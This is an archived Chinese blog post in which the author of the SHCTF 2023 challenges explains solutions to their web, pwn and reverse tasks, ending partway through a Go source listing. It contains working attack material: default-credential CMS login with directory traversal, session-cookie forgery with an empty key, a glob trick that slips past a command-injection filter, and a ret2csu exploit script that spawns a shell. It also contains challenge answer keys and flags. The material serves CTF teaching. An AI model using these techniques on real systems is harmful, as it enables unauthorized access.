---
title: SHCTF2023 出题人wp (19题)
author: shenghuo2
blog_name: shenghuo2's Blog
blog_url: https://blog.shenghuo2.top/
source_url: https://blog.shenghuo2.top/posts/shctf2023-%E5%87%BA%E9%A2%98%E4%BA%BAwp-19%E9%A2%98
published_at: '2023-10-31'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
- Crypto
- Web
- Pwn
- Misc
- Reverse
- Blockchain
summary: Intro 这次SHCTF 2023我一共出了19道题（如果有写错的部分，请师傅们见谅） week1的密码和misc质量很无语，我没出week1的misc 怕放在一起被骂 出的大部分都是动态附件的题目，用于检查py情况 出题情况：
  1 2 3 4 5 6 Web*4 Pwn*3 Re*3 Crypto*3 Misc*4...
license: 版权归原作者所有
content_hash: sha256:71ce48816d110760a675878ff36c8f47b7924789997dc276a0d3c5dfd31e5174
---

> **原文标题**：SHCTF2023 出题人wp (19题)
> **作者 / 博客**：shenghuo2（[shenghuo2's Blog](https://blog.shenghuo2.top/)）
> **原文链接**：<https://blog.shenghuo2.top/posts/shctf2023-%E5%87%BA%E9%A2%98%E4%BA%BAwp-19%E9%A2%98>
> **发布日期**：2023-10-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

警告

本文最后更新于 2023-11-01，文中内容可能已过时。

Intro

> 这次SHCTF 2023我一共出了19道题（如果有写错的部分，请师傅们见谅）
>
> week1的密码和misc质量很无语，我没出week1的misc ~~怕放在一起被骂~~
>
> 出的大部分都是动态附件的题目，用于检查py情况
>
> > 出题情况：
> >
> > ```
> > Web*4
> > Pwn*3
> > Re*3
> > Crypto*3
> > Misc*4
> > Blockchain*2
> > ```
> >
> > > ```
> > > 其中动态附件的题目有
> > > RE: crackme、 喵？喵。喵！(动态靶机生成题目附件)
> > > CRYPTO: 全部
> > > MISC：远在天边近在眼前、尓纬玛
> > > ```
> >
> > 作为主要赛事运维，写了几乎所有的docker镜像，(40个)
>
> 写wp写不动了，下次再也不出这么多题了

## web

### [WEEK1]纸飞机

> 小飞棍来喽

首先查看页面的源代码，可以看到这么一个js文件，一般像这种网页上简单的游戏题，其背后的运行逻辑都是写在JavaScript（js）文件里的，包括达到条件后弹出的flag也会写在里面，所以我们可以从js文件入手

```
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01 Transitional//EN" "http://www.w3.org/TR/html4/loose.dtd">
<html>
<head>
    <title></title>
    <meta http-equiv="content" content="text/html" charset="utf-8"/>
    <link rel="stylesheet" type="text/css" href="css/main.css"/>
</head>

<body>
<div id="contentdiv">
    <div id="startdiv">
        <button onclick="begin()">开始游戏</button>
    </div>
    <div id="maindiv">
        <div id="scorediv">
            <label>分数：</label>
            <label id="label">0</label>
        </div>
        <div id="suspenddiv">
            <button>继续</button><br/>
            <button>重新开始</button><br/>
            <button>回到主页</button>
        </div>
        <div id="enddiv">
            <p class="plantext">本次游戏分数</p>
            <p id="planscore">0</p>
            <div><button onclick="jixu()">继续</button></div>
        </div>
    </div>
</div>
<script type="text/javascript" src="js/main.js"></script>
</body>
</html>
```

在js文件里可以找到这么一段Unicode编码，同时可以看到这个function里有alert函数（即弹窗作用）
猜测这里存在flag，拿去Unicode解码得到flag

```
function won(){
var galf = "\u005a\u006d\u0078\u0068\u005a\u0033\u0074\u0069\u004f\u0057\u0059\u0078\u004f\u0044\u004e\u006a\u004e\u0053\u0030\u0031\u004d\u007a\u0041\u0077\u004c\u0054\u0052\u006d\u004d\u0047\u0045\u0074\u004f\u0044\u0068\u0069\u004f\u0043\u0030\u007a\u004e\u007a\u004d\u0077\u004d\u006d\u0052\u006a\u004d\u0044\u0051\u0030\u005a\u0054\u0052\u0039\u000a";
	alert(atob(galf));
}
```

![image-20231030164316712](./images/01.webp)

当然这个函数可以直接调用

![image-20231030163844938](./images/02.webp)

审计一下的话

```
    this.planmove=function(){
        if(scores<=5000){
            this.imagenode.style.top=this.imagenode.offsetTop+this.plansudu+"px";
        }
        else if(scores>5000&&scores<=10000){
            this.imagenode.style.top=this.imagenode.offsetTop+this.plansudu+1+"px";
        }
        else if(scores>10000&&scores<=15000){
            this.imagenode.style.top=this.imagenode.offsetTop+this.plansudu+2+"px";
        }
        else if(scores>15000&&scores<=20000){
            this.imagenode.style.top=this.imagenode.offsetTop+this.plansudu+3+"px";
        }
        else if(scores>20000&&scores<=30000){
            this.imagenode.style.top=this.imagenode.offsetTop+this.plansudu+4+"px";
        }
        else if(scores>30000&&scores<=40000){
            this.imagenode.style.top=this.imagenode.offsetTop+this.plansudu+5+"px";
        }
        else if(scores>40000&&scores<=50000){
            this.imagenode.style.top=this.imagenode.offsetTop+this.plansudu+6+"px";
        }
        else if(scores>50000&&scores<=60000){
            this.imagenode.style.top=this.imagenode.offsetTop+this.plansudu+7+"px";
        }
        else if(scores>60000&&scores<=70000){
            this.imagenode.style.top=this.imagenode.offsetTop+this.plansudu+8+"px";
        }
        else{
            this.imagenode.style.top=this.imagenode.offsetTop+this.plansudu+15+"px";
        }
		if(scores>99999){
        selfplan.imagenode.src="image/boom.png";
        enddiv.style.display="block";
        planscore.innerHTML=scores;
        if(document.removeEventListener){
            mainDiv.removeEventListener("mousemove",yidong,true);
            bodyobj.removeEventListener("mousemove",bianjie,true);
        }
        else if(document.detachEvent){
            mainDiv.detachEvent("onmousemove",yidong);
            bodyobj.removeEventListener("mousemove",bianjie,true);
        }
        clearInterval(set);
		won();
		}
    }
```

可以知道是在分数大于99999的时候会执行`won()`函数

所以也可以改分数

![image-20231030164226920](./images/03.webp)

### [WEEK2]EasyCMS

> 启动会稍 **慢** 一些，请稍等
>
> hint:本题不需要扫描，请不要扫描平台

打开可以知道是`taoCMS`，可以搜一下

![image-20231030165727448](./images/04.webp)

基本上都需要先登录到后台， 搜一个默认密码登进去后台

跳转的时候，改一下就行

```
http://112.6.51.212:32971/admin/admin.php
```

再搜一下，taoCMS的默认密码

```
账户admin
密码tao
```

![image-20231030170023043](./images/05.webp)

在文件管理可以发现，可以目录穿越

根目录读flag就行

![image-20231030170357731](./images/06.webp)

### [WEEK3]快问快答

> ```
> 男：尊敬的领导，老师
> 女：亲爱的同学们
> 合：大家下午好！
> 男：伴着优美的音乐，首届SHCTF竞答比赛拉开了序幕。欢迎大家来到我们的比赛现场。
> ```

解题思路

看源码部分，可以看到一些提示

```
<body>
    <h1>SHCTF 快问快答</h1>
    <p class="message">连续答对50题得到flag<br></p class="message">
    <form method="POST">
        <h3>题目：7715 ÷ 2976 = ?</h3>
        <!-- tips: "与" "异或"  就是二进制的"与"   "异或" 运算 -->
        <!-- 怕写成^ &不认识（ -->
        <input type="number" placeholder="请输入答案" name="answer" required>
        <button type="submit">提交</button>
    </form>
    <p>你已经答对了0题</p>
    <!-- 出错后成绩归零0 -->
    <p class="message"></p class="message">
</body>
```

测试可以知道，要求在题目刷新后的1~2秒之间回答

那肯定得用脚本做题了，注意本题的连续答对50次是不是对于整个容器，而是对用户分配了token

所以不能只用requests库的get，至少要用requests的`Session`类

出题人EXP:

```
import requests
import re
import time

session = requests.Session()
url = 'http://112.6.51.212:30442/'
for i in range(50):
    # try:
    response = session.get(url,verify=False)
    x = response.text
    # 定义正则表达式模式

    pattern = r'<h3>(.*?)</h3>'

    # 使用 re 模块的 findall 方法匹配所有符合模式的字符串
    result = re.findall(pattern, x)[0].split('=')
    print(result)
    answer = eval(result[0][3:].replace('x','*').replace('÷','//').replace('异或','^').replace('与','&'))
    print(answer)
    data = {
        'answer': str(answer),
        }
    time.sleep(1)
    x2 = session.post(url,data=data)
    # print(x2.text)
    print(re.findall(r'<p>(.*?)</p>', x2.text))
    print(re.findall(r'<p class="message">(.*?)</p class="message">', x2.text))
print(x2.text)
```

再来看用js的做法，以下exp来自 [未定义变量](https://linmur.top/post/shctf-2023-web-writeup/#%E5%BF%AB%E9%97%AE%E5%BF%AB%E7%AD%94) 师傅

```
setTimeout(() => {
    source = document.querySelector("body > form > h3").innerText.substr(3).split(' ');
    a = parseInt(source[0]); op = source[1]; b = parseInt(source[2]);
    calc = (a, op, b) => {
        if (op == 'x') {
            return a * b;
        } else if (op == '+') {
            return a + b;
        } else if (op == '-') {
            return a - b;
        } else if (op == '与') {
            return a & b;
        } else if (op == '÷') {
            return a / b;
        } else if (op == '异或') {
            return a ^ b;
        }
    }
    document.querySelector("body > form > input[type=number]").value = parseInt(calc(a, op, b)).toString();
    document.querySelector("body > form > button").click();
}, 500)
```

再来看`Nebula`师傅使用 selenium 库 模拟点击的脚本

```
import time
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
url='http://112.6.51.212:32321/'#修改 url 地址即可
driver = webdriver.Edge() # 使用 Edge 浏览器，可以根据需要选择其他浏览器driver.maximize_window() #窗口最大化
driver.get(url)
#访问登录页面
for i in range(50):
    problem=driver.find_element(By.TAG_NAME,'h3').text
    problem=problem[3:-3]
    print(problem)
    if '与' in problem:
        problem = problem.replace('与', '&')
    if '异或' in problem:
        problem = problem.replace('异或', '^')
    if '÷' in problem:
        problem = problem.replace('÷', '//')
    if 'x' in problem:
        problem = problem.replace('x', '*')
    #time.sleep(10)
    print('-------------------')
    result=eval(problem)
    print(result)
    print('-------------------')
    driver.find_element(By.TAG_NAME,'input').click()
    driver.find_element(By.TAG_NAME,'input').send_keys(result)
    time.sleep(1)
    driver.find_element(By.TAG_NAME,'button').click()
    a=driver.find_element(By.TAG_NAME,'p')
input("按 Enter 键关闭浏览器...")
```

学到了学到了

### [WEEK3]gogogo

> <(￣︶￣)↗[GO!]

下载附件，是用go的[gin框架](https://so.csdn.net/so/search?q=gin%e6%a1%86%e6%9e%b6&spm=1001.2101.3001.7020)写的后端，cookie-session是由[gorilla/sessions](https://github.com/gorilla/sessions)来实现，而sessions库使用了另一个库：[gorilla/securecookie](https://github.com/gorilla/securecookie)来实现对cookie的安全传输。

查看源码，发现主要部分在`route.go`部分，需要admin才有权限查看文件得到flag

总共有两个路由，一个“/“路由，一个”/readflag"路由

根路由 `/`

```
package main

import (
	"main/route"

	"github.com/gin-gonic/gin"

)

func main() {
	r := gin.Default()
	r.GET("/", route.Index)
	r.GET("/readflag", route.Readflag)
	r.Run("0.0.0.0:8000")
}
```

最主要的一部分

```
var store = sessions.NewCookieStore([]byte(os.Getenv("SESSION_KEY")))

func Index(c *gin.Context) {
	session, err := store.Get(c.Request, "session-name")
	if err != nil {
		http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
		return
	}
	if session.Values["name"] == nil {
		session.Values["name"] = "User"
		err = session.Save(c.Request, c.Writer)
		if err != nil {
			http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
			return
		}
	}

	c.String(200, "Hello, User. How to become admin?")

}
```

可以看到，这里将判断是否携带了cookie，如果cookie中的name为空，就将其设置为user。并且有一个细节，无论是否是管理员，根路由永远都会返回

```
Hello, User. How to become admin?
```

想到需要伪造session

上面通过获取环境变量中的SESSION_KEY来获取生成`secure cookie`。只能对SESSION_KEY进行猜测，猜测并未设置SESSION_KEY。在本地运行程序，将SESSION_KEY置为空从而伪造cookie。

这里将`route.go`修改一下

```
var store = sessions.NewCookieStore([]byte(os.Getenv("SESSION_KEY")))

func Index(c *gin.Context) {
	session, err := store.Get(c.Request, "session-name")
	if err != nil {
		http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
		return
	}
	if session.Values["name"] == "" {
		session.Values["name"] = "admin"
		err = session.Save(c.Request, c.Writer)
		if err != nil {
			http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
			return
		}
	}

	c.String(200, "Hello, User. How to become admin?")

}
```

之后在附件目录

命令行go run main.go

之后访问127.0.0.1:8000获取session

![image-20231030173340312](./images/07.webp)

得到`session`

```
MTY5NjU4NDE0OHxEdi1CQkFFQ180SUFBUkFCRUFBQUlfLUNBQUVHYzNSeWFXNW5EQVlBQkc1aGJXVUdjM1J5YVc1bkRBY0FCV0ZrYldsdXysV4NxGfmmxi8T_k5RdAIUVa9tJvZeKhYCyAgeuPTHYA==
```

![image-20231030173309623](./images/08.webp)

然后就是`readflag`路由下面，如何读取flag

先来看`readfile.go`的实现

```
package readfile

import (
	"os/exec"
)

func ReadFile(path string) (string2 []byte) {
	defer func() {
		panic_err := recover()
		if panic_err != nil {

		}
	}()
	cmd := exec.Command("bash", "-c", "strings  "+path)
	string2, err := cmd.Output()
	if err != nil {
		string2 = []byte("文件不存在")
	}
	return string2
}
```

用的`bash`终端下的`string`函数

再去看正则过滤

```
reg := regexp.MustCompile(`[b-zA-Z_@#%^&*:{|}+<>";\[\]]`)

if reg.MatchString(path) {

    http.Error(c.Writer, "nonono", http.StatusInternalServerError)
    return
}

var data []byte
if path != "" {
    data = readfile.ReadFile(path)
} else {
    data = []byte("请传入参数")
}
```

没过滤 `/?a`

直接用`/??a?`匹配

也就是直接访问

```
http://112.6.51.212:32997/readflag?filename=/??a?
```

即可

exp

```
import requests
cookies = {
    'session-name': 'MTY5NjU4NDE0OHxEdi1CQkFFQ180SUFBUkFCRUFBQUlfLUNBQUVHYzNSeWFXNW5EQVlBQkc1aGJXVUdjM1J5YVc1bkRBY0FCV0ZrYldsdXysV4NxGfmmxi8T_k5RdAIUVa9tJvZeKhYCyAgeuPTHYA==',
}
print(requests.get('http://112.6.51.212:32997/readflag?filename=/??a?', cookies=cookies).text)
```

```
Congratulation! You are admin,But how to get flag?
{"success":"read: flag{Ea5Y_cOMe_Ea5Y_9OoO_0893b76b453f}\n"}
```

## pwn

### [WEEK1]hard nc

考点是对于linux命令的熟悉程度

使用NC连接

![image-20231030181639562](./images/09.webp)

连上就是得到shell的状态

尝试`cat flag`

```
cat flag
flag not in here
try to find it
```

再找找flag

尝试cat gift2

```
cat gift2
cat: gift2: Is a directory
```

进去看一下

```
cd gift2
ls
flag2
cat flag2
ZDEtYTZkOC05YzRhMjEzZmIzYzJ9Cg==
congratulations you find another part of flag
but you need to decode it
try to recall it.
```

得到了一段base64编码后的flag

用https://cyberchef.org/ 解码

![image-20231030181929950](./images/10.webp)

发现是半段flag，还需要再找前半段

用`ls -al` 列出所有文件，包括隐藏文件

```
ls -al
total 72
drwxr-x---  1 0 1000 4096 Oct 30 10:14 .
drwxr-x---  1 0 1000 4096 Oct 30 10:14 ..
-rwxr-x---  1 0 1000  220 Apr  4  2018 .bash_logout
-rwxr-x---  1 0 1000 3771 Apr  4  2018 .bashrc
-r--r--r--  1 0    0   81 Oct 30 10:14 .gift
-rwxr-x---  1 0 1000  807 Apr  4  2018 .profile
drwxr-x---  2 0 1000 4096 Sep 26 11:43 bin
drwxr-xr-x  2 0    0 4096 Sep 26 11:43 dev
-r--r--r--  1 0    0   32 Oct 30 10:14 flag
drwxr-xr-x  2 0    0 4096 Oct 30 10:14 gift2
drwxr-x--- 15 0 1000 4096 Sep 26 11:43 lib
drwxr-x---  3 0 1000 4096 Sep 26 11:43 lib32
drwxr-x---  2 0 1000 4096 Sep 26 11:43 lib64
-rwxr-x---  1 0 1000 8520 Sep 26 11:42 pwn
```

可以看到一个名为`.gift`的文件

> 在Linux 中,文件名以“.”开头的文件会被视为隐藏文件

所以直接ls命令会看不到

```
cat .gift
flag{8f0fb03b-465e-4c
just a part of flag
try to find another flag
Come on, guys
```

拼接得到完整flag

### [WEEK1]口算题

> 你知道怎么用pwntools吗

交互题

![image-20231030182904984](./images/11.webp)

设计了6种运算，随机生成

其中要注意的是除法用的python的除，保留小数点

必须用python计算才是正确的，使用eval函数

```
from pwn import *

context.log_level = 'debug'

r = remote('112.6.51.212',30066)

r.sendlineafter(b"...",'')
for i in range(300):
    r.recvline()
    tmp = (r.recvline()).decode()[:-3].replace('×','*').replace('÷','/').strip().replace('\\n','')
    result = eval(tmp)

    r.sendline(str(result))
    r.recvline()
print(r.recv())
```

![image-20231030183108330](./images/12.webp)

### [WEEK3]Start Your PWN!

> Stack overflow is the beginning of the journey

> 考点:ret2csu

read函数可溢出

ida看到libc初始化片段`__libc_csu_init`可用，我们可以通过payload布局csu片段

write函数已经执行过，可泄露真实地址，从而利用它获取libc版本

ida可以得到write和main的地址

ropgadget获取可用片段

```
from pwn import*
# p=process('./pwn')
p = remote('112.6.51.212',30082)
libc=ELF('libc-2.31.so')

write_got=0x601018
main_addr=0x400699
pop_addr=0x40076A
mov_addr=0x400750

pop_rdi=0x400773
ret=0x400506

payload=b'a'*0x108+p64(pop_addr)+p64(0)+p64(1)+p64(write_got)+p64(1)+p64(write_got)+p64(8)+p64(mov_addr)+b'a'*(0x8+8*6)+p64(main_addr)
p.recvuntil('Please:\n')
p.sendline(payload)
write_addr=u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
success(hex(write_addr))

libc_base=write_addr-libc.sym['write']
sys=libc_base+libc.sym['system']
binsh=libc_base+next(libc.search(b"/bin/sh\x00"))

payload=b'a'*0x108+p64(ret)+p64(pop_rdi)+p64(binsh)+p64(sys)
p.recvuntil('Please:\n')
p.sendline(payload)
p.interactive()
```

## reverse

### [WEEK1]ez_apk

apk逆向，用GDA反编译

<https://github.com/charles2gan/GDA-android-reversing-Tool>

![image-20231030184442367](./images/13.webp)

找main activity的位置

```
package cn.shenghuo2.ctf.ez_apk.MainActivity;
import androidx.appcompat.app.AppCompatActivity;
import android.widget.EditText;
import java.lang.String;
import java.lang.Object;
import java.security.MessageDigest;
import java.math.BigInteger;
import java.lang.Exception;
import android.os.Bundle;
import android.view.View;
import android.widget.TextView;
import android.widget.Button;
import cn.shenghuo2.ctf.ez_apk.MainActivity$1;
import android.view.View$OnClickListener;

public class MainActivity extends AppCompatActivity	// class@000010 from classes3.dex
{
    private Object DigestUtils;
    private Button button;
    private TextView flag;
    private EditText input_1;

    public void MainActivity(){
       super();
    }
    static EditText access$000(MainActivity x0){
       return x0.input_1;
    }
    public static Object confusion(String str){
       try{
          MessageDigest md = MessageDigest.getInstance("MD5");
          md.update(str.getBytes());
          return new BigInteger(1, md.digest()).toString(16);
       }catch(java.lang.Exception e0){
          e0.printStackTrace();
          return null;
       }
    }
    protected void onCreate(Bundle savedInstanceState){
       super.onCreate(savedInstanceState);
       this.setContentView(R.layout.activity_main);
       String secret = "5TAYhycAPT1aAd535TGdWYQ8CvfoRjErGEreqhDpqv1LydTqd3mxuK2hhUp9Pws3u9mq6eX";
       this.flag = this.findViewById(0x7f0800c0);
       this.input_1 = this.findViewById(0x7f0800df);
       Button uButton = this.findViewById(R.id.button);
       this.button = uButton;
       uButton.setOnClickListener(new MainActivity$1(this, secret));
    }
}
```

`confusion`函数不用管，他真的是混淆视线的，都没用到

```
class MainActivity$1 implements View$OnClickListener	// class@00000f from classes3.dex
{
    final MainActivity this$0;
    final String val$secret;

    void MainActivity$1(MainActivity this$0,String p1){
       this.this$0 = this$0;
       this.val$secret = p1;
       super();
    }
    public void onClick(View view){
       String message = MainActivity.access$000(this.this$0).getText().toString();
       String str3 = encrypt.encode(message.getBytes(StandardCharsets.UTF_8));
       if (this.val$secret.equals(str3)) {
          Toast.makeText(this.this$0.getApplication(), "flag正确", 1).show();
       }else {
          Toast.makeText(this.this$0.getApplication(), "flag错误，再去撅一会", 0).show();
       }
       return;
    }
}
```

重点就是`encrypt.encode`

```
package cn.shenghuo2.ctf.ez_apk.encrypt;
import java.lang.String;
import java.util.Arrays;
import java.lang.Object;

public class encrypt	// class@000011 from classes3.dex
{
    private static final char[] ALPHABET;
    private static final char ENCODED_ZERO;
    private static final int[] INDEXES;

    static {
       char[] uocharArray = "9LfnoVpi1HrzBSKxhNFeyY745R2g3QmqsTCZJuDvcMdkE8wPGbUXajtAW6".toCharArray();
       encrypt.ALPHABET = uocharArray;
       encrypt.ENCODED_ZERO = uocharArray[0];
       int[] ointArray = new int[128];
       encrypt.INDEXES = ointArray;
       Arrays.fill(ointArray, -1);
       int i = 0;
       char[] aLPHABET = encrypt.ALPHABET;
       while (i < aLPHABET.length) {
          encrypt.INDEXES[aLPHABET[i]] = i;
          i++;
       }
    }
    public void encrypt(){
       super();
    }
    private static byte divmod(byte[] number,int firstDigit,int base,int divisor){
       int remainder = 0;
       for (int i = firstDigit; i < number.length; i++) {
          int digit = number[i] & 0x00ff;
          int ix = remainder * base;
          ix = ix + digit;
          int ix1 = ix / divisor;
          number[i] = (byte)ix1;
          remainder = ix % divisor;
       }
       return (byte)remainder;
    }
    public static String encode(byte[] input){
       if (!input.length) {
          return "";
       }
       int zeros = 0;
       while (zeros < input.length && !input[zeros]) {
          zeros++;
       }
       input = Arrays.copyOf(input, input.length);
       char[] encoded = new char[(input.length * 2)];
       int outputStart = encoded.length;
       int inputStart = zeros;
       while (inputStart < input.length) {
          outputStart--;
          encoded[outputStart] = encrypt.ALPHABET[encrypt.divmod(input, inputStart, 256, 58)];
          if (!input[inputStart]) {
             inputStart++;
          }
       }
       while (outputStart < encoded.length && encoded[outputStart] == encrypt.ENCODED_ZERO) {
          outputStart++;
       }
       zeros--;
       while (zeros >= 0) {
          outputStart--;
          encoded[outputStart] = encrypt.ENCODED_ZERO;
       }
       return new String(encoded, outputStart, (encoded.length - outputStart));
    }
}
```

关于如何发现这是base58的换表，有几个思路：

- 表的长度是58
- 搜索代码，是网上的base58加密

  ![image-20231030185201078](./images/14.webp)
- encoded[outputStart] = encrypt.ALPHABET[encrypt.divmod(input, inputStart, 256, 58)];
- ~~一眼丁真~~

密文

```
5TAYhycAPT1aAd535TGdWYQ8CvfoRjErGEreqhDpqv1LydTqd3mxuK2hhUp9Pws3u9mq6eX
```

被替换的表

```
9LfnoVpi1HrzBSKxhNFeyY745R2g3QmqsTCZJuDvcMdkE8wPGbUXajtAW6
```

exp

```python
print(__import__('base58').b58decode("5TAYhycAPT1aAd535TGdWYQ8CvfoRjErGEreqhDpqv1LydTqd3mxuK2hhUp9Pws3u9mq6eX".translate(str.maketrans("9LfnoVpi1HrzBSKxhNFeyY745R2g3QmqsTCZJuDvcMdkE8wPGbUXajtAW6", "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"))).decode())
```

用在线网站也行：如cyberchef

```
flag{Jue_1_ju3_Y0ung_and_G0at_1s_go0d_for_yOuR_body}
```

### [WEEK3]crackme

先确定文件类型

![image-20230912120157717](./images/15.webp)

lua字节码

找个软件反编译，我推荐的是`unluac`

java最大的特点就是跨平台，所以环境好配，其他还有什么c配环境很麻烦

```
java -jar unluac_2023_07_04.jar crackme >> crackme.lua
```

还原出来lua源码

```
print("please input your flag:")
flag = io.read()
code = {}
secret = {
    54, 57, 566, 532, 1014, 1, 7, 508, 10, 12, 498, 494, 6, 24, 14, 20, 489, 492, 0, 10, 490, 498, 517, 539, 21, 528, 517, 530, 543, 9, 13, 0, 4, 51, 562, 518, 519, 523, 3, 525, 522, 517, 3, 570, 570, 59, 62, 566, 551, 31, 1, 594, 117, 15
}
l = string.len(flag)
for i = 1, l do
  num = ((string.byte(flag, i) + i) % 333 + 444) % 555 - 1
  table.insert(code, num)
end
for i = 1, l do
  x = i - 1
  if i + 2 >= l then
    code[i] = code[i % l + 1] ~ code[(i + 1) % l + 1]
  else
    code[i] = code[(i + 1) % l] ~ code[(i + 2) % l]
  end
end
for i = 1, l do
  if secret[i] ~= code[i] then
    print("Incorrect")
    return
  end
end
print("You win,flag is", flag)
```

一个数组按位加密的过程，lua和其他语言有一个很大的不同就是数组下标(index)从1开始

具体加密过程，看不懂的自己问gpt

这里提供两个exp

```
import string

# 定义一个字符串code_，用于存储输入的字符
code_ =  [54, 57, 566, 532, 1014, 1, 7, 508, 10, 12, 498, 494, 6, 24, 14, 20, 489, 492, 0, 10, 490, 498, 517, 539, 21, 528, 517, 530, 543, 9, 13, 0, 4, 51, 562, 518, 519, 523, 3, 525, 522, 517, 3, 570, 570, 59, 62, 566, 551, 31, 1, 594, 117, 15]
# 定义一个字符串flag_，用于存储输出的字符
flag_ = 'flag{'
print(len(code_))
# 定义一个变量x，用于记录当前循环的位置
x = 3
# 循环执行，直到x等于code_的长度减1
while True:
    # 如果x等于code_的长度减1，则跳出循环
    if x == len(code_)-1:
        break
    # 循环执行，每次循环都会更改flag_的值
    for s in string.printable:
        flag = flag_+s+'0'
        code = ''
        l = len(flag)
        # 循环执行，每次循环都会更改code的值
        for i in range(l):
            num = ((ord(flag[i]) + i) % 333 + 444) % 555
            code += chr(num)
        # 将code转换为字符串
        code = list(map(ord, code))
        # 循环执行，每次循环都会更改code的值
        for i in range(l):
            code[i] = code[i] ^ code[(i + 1) % l] ^ code[(i + 2) % l] ^ code[i]
        # 如果code[x]等于code_[x]，则打印flag_，并将x加1
        if code[x] == code_ [x]:
            print(flag_)
            # print(x)
            x += 1
            flag_+=s
            print(flag_)
            break

# 这段代码使用了一个while循环来遍历字符串printable中的每个字符s，将s与'0'连接起来，得到一个新字符串flag。然后，它创建了一个空字符串code，长度与flag相同。接下来，它使用一个for循环遍历flag中的每个字符，计算每个字符的ASCII码，并将结果添加到code中。最后，它使用一个for循环遍历code中的每个字符，执行异或操作。在每次迭代中，它会将当前字符与前面的两个字符进行异或操作，并将结果存储在code中。

# 在循环中，它会检查x是否等于code_的长度减1。如果是，则跳出循环。然后，它会继续遍历字符串printable，将每个字符与'0'连接起来，直到得到一个长度与code_相同的字符串flag。接下来，它会更新x的值，使其等于当前字符的索引加1。最后，它会将当前字符添加到flag中，并打印flag。
```

```
import string

# 定义一个函数，用于计算字符串中的每一个字符的异或值
secret = [54, 57, 566, 532, 1014, 1, 7, 508, 10, 12, 498, 494, 6, 24, 14, 20, 489, 492, 0, 10, 490, 498, 517, 539, 21, 528, 517, 530, 543, 9, 13, 0, 4, 51, 562, 518, 519, 523, 3, 525, 522, 517, 3, 570, 570, 59, 62, 566, 551, 31, 1, 594, 117, 15]
# 计算字符串长度
l = len(secret)
flag = ''
# 将字符串中的最后一个字符的异或值设置为最后一个字符的字符串长度减一
secret[-1] = ((ord('}') + l-1) % 333 + 444) % 555
# 遍历字符串中的每一个字符
for i in range(l-2, 0, -1):
    # 遍历字符串中的每一个字符，并且每次循环的字符串长度为当前字符的字符串长度减一
    for j in string.printable:
        # 如果当前字符的异或值与最后一个字符的异或值相等，则将当前字符的异或值设置为下一个字符的异或值
        if secret[i+1] ^ secret[i-1] == (((ord(j) + i + 1) % 333 + 444) % 555):
            secret[i] = secret[i+1] ^ secret[i-1]
            break

# 遍历字符串中的每一个字符
for i in range(l):
    # 遍历字符串中的每一个字符，并且每次循环的字符串长度为当前字符的字符串长度
    for j in string.printable:
        # 如果当前字符的异或值与最后一个字符的异或值相等，则将当前字符的字符串追加到字符串中
        if ((ord(j) + i) % 333 + 444) % 555 == secret[i]:
            flag += j
            break
# 输出计算结果
print('f' + flag)
```

好像差不多意思 ，都是按位爆破

```
QLNU{C000ngr4tulat1ons!Y0u_Cr4cked_m3!!!}
```

### [WEEK3]喵？喵。喵！

> 请 **开启实例**， 稍等十几秒后，使用浏览器访问获取附件 若未响应请再稍等一会
>
> ```
> 喵喵喵喵喵喵喵喵;喵喵喵喵;喵;喵;喵喵;喵喵喵喵喵喵喵喵喵喵;喵喵喵喵;喵喵;喵;;喵喵喵;喵喵喵喵;喵喵;喵喵喵喵;喵喵喵;喵喵喵喵喵喵;喵喵喵喵;喵喵喵;喵喵喵喵喵;喵喵;喵喵喵;喵喵喵喵喵;喵喵喵;喵喵喵;喵喵;喵;喵喵喵喵喵喵喵;喵喵喵喵喵喵喵喵喵;喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵喵;喵喵喵喵喵喵喵喵;喵喵喵喵喵喵;喵喵喵;喵喵喵喵喵喵喵喵喵喵;
> ```
>
> hint:The title description doesn’t help, don’t dwell on it

描述里的这段，其实是 `meowlang` 的一段示例程序

效果是输出一串斐波那契数列数量的猫咪emoji

所以不用管他

这题我也不理解为什么会卡住,可能是ida反编译go的程序过于抽象

~~详细题解得等到农历新年左右才有时间写了~~

动调一下就能看到

这是 **李青帝** 师傅的题解

![image-20231031200947060](./images/16.webp)

> iv是`SHCTF_2023_S0_e4sy_m1ao`的前十六位
>
> key是`SHCTF_2023_S0_e4sy_m1ao`的后十六位

然后解AES即可

exp.py

```
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import base64

key = b"SHCTF_2023_S0_e4sy_m1ao"[-16:]
iv =  b"SHCTF_2023_S0_e4sy_m1ao"[:16]

aes = AES.new(key, AES.MODE_CBC,iv)

flag = "nGxlpPB/DX81FlvivUfr/Nq/QEzHabQmtrUYr8f8idE2XgVB8Gi+/KpbTIhLfGIYMaeYhziq7ur3GyfB65+Jog=="

encrypt_flag = unpad(aes.decrypt(base64.b64decode(flag.encode())),AES.block_size).decode()
print(encrypt_flag)
```

附赠一份题目源码

题目源码

```
package main

import (
        "bytes"
        "crypto/aes"
        "crypto/cipher"
        "encoding/base64"
        "fmt"
        "time"
)

func main() {
        f1ag := "nGxlpPB/DX81FlvivUfr/Nq/QEzHabQmtrUYr8f8idE2XgVB8Gi+/KpbTIhLfGIYMaeYhziq7ur3GyfB65+Jog=="
        var flag string
        typeWriter("请输入你的 flag 喵 :")
        fmt.Scanln(&flag)
        key := []byte("SHCTF_2023_S0_e4sy_m1ao")
        data, _ := imReallyIsAESencrypt([]byte(flag), key)
        if f1ag == base64.StdEncoding.EncodeToString(data) {
                typeWriter("flag正确喵")
        } else {
                typeWriter("flag错误喵\n又到了每周撅群主得flag的时候了喵")
        }
}
func typeWriter(text string) {
        for _, r := range text {
                fmt.Printf("%c", r)
                time.Sleep(time.Millisecond * 150)
        }
}

